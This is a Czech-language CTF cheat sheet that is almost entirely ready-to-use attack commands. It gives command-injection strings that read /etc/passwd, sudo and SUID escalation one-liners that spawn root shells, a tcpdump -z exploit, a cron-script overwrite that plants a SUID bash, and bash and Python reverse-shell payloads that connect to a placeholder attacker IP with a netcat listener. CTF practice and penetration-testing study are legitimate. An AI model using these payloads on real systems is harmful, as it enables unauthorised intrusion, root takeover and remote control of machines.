

```markdown
# CTF Cheat Sheet

---

<details>
<summary><b>1. Command Injection</b></summary>

**Základní test:** Do formuláře/URL zadej `127.0.0.1; id` nebo `127.0.0.1 | whoami`.

**Oddělovače:**
* `;` (středník)
* `|` (pipe)
* `&&` (pokud první uspěje)
* `||` (pokud první selže)

**Obejití mezer:**
```bash
127.0.0.1;cat${IFS}/etc/passwd
```

**Slepá injekce (Blind):**
```bash
127.0.0.1; sleep 10
```
*(Pokud se stránka načítá o 10 vteřin déle, příkaz proběhl).*

</details>

<details>
<summary><b>2. Privilege Escalation - Sudo</b></summary>

**Průzkum:** Napiš `sudo -l` (hledej programy s NOPASSWD).

**Rychlé exploity (GTFOBins -> Sudo):**
* **Vim:** `sudo vim -c ':!/bin/sh'`
* **Less/More/Man:** `sudo less /etc/passwd` -> uvnitř napiš `!sh`
* **Find:** `sudo find . -exec /bin/sh \; -quit`
* **Awk:** `sudo awk 'BEGIN {system("/bin/sh")}'`
* **Python:** `sudo python3 -c 'import os; os.system("/bin/sh")'`

**Složitější (Tcpdump):**
```bash
echo 'cp /bin/sh /tmp/sh; chmod +s /tmp/sh' > /tmp/exploit
sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/exploit -Z root
/tmp/sh -p
```
</details>

<details>
<summary><b>3. Privilege Escalation - SUID</b></summary>

**Hledání SUID souborů:**
```bash
find / -perm -4000 -type f 2>/dev/null
```

**Zneužití:** Pokud najdeš program (např. `find`, `nmap`), jdi na GTFOBins -> SUID.
Příklad pro find: `./find . -exec /bin/sh -p \; -quit` (Všimni si `-p`, zachová root práva).
</details>

<details>
<summary><b>4. Privilege Escalation - Cron</b></summary>

**Hledání zranitelností:**
```bash
cat /etc/crontab
ls -la /etc/cron.*
```

**Zneužití:** Pokud najdeš skript, který root pravidelně spouští a ty do něj máš právo zápisu, přepiš ho:
```bash
echo "cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash" > /cesta/k/skriptu.sh
```
Počkej minutu, až to cron spustí, a pak napiš: `/tmp/rootbash -p`
</details>

<details>
<summary><b>5. Reverse Shell</b></summary>

**Krok 1: Posluchač (na tvém stroji)**
```bash
nc -lvnp 4444
```

**Krok 2: Payload (přes Command Injection)**
Bash:
```bash
; bash -i >& /dev/tcp/TVOJE_IP/4444 0>&1
```
Python 3:
```bash
; python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("TVOJE_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

**Krok 3: Upgrade Shellu (pokud se netiskne správně)**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
</details>

<details>
<summary><b>6. Tipy a triky</b></summary>

**URL Encoding (pro prohlížeč):**
* Středník `;` = `%3B`
* Ampersand `&` = `%26`
* Mezera = `%20` nebo `+`

**SSH chyba (starý server):**
```bash
ssh -oHostKeyAlgorithms=+ssh-rsa user@IP
```
</details>
```

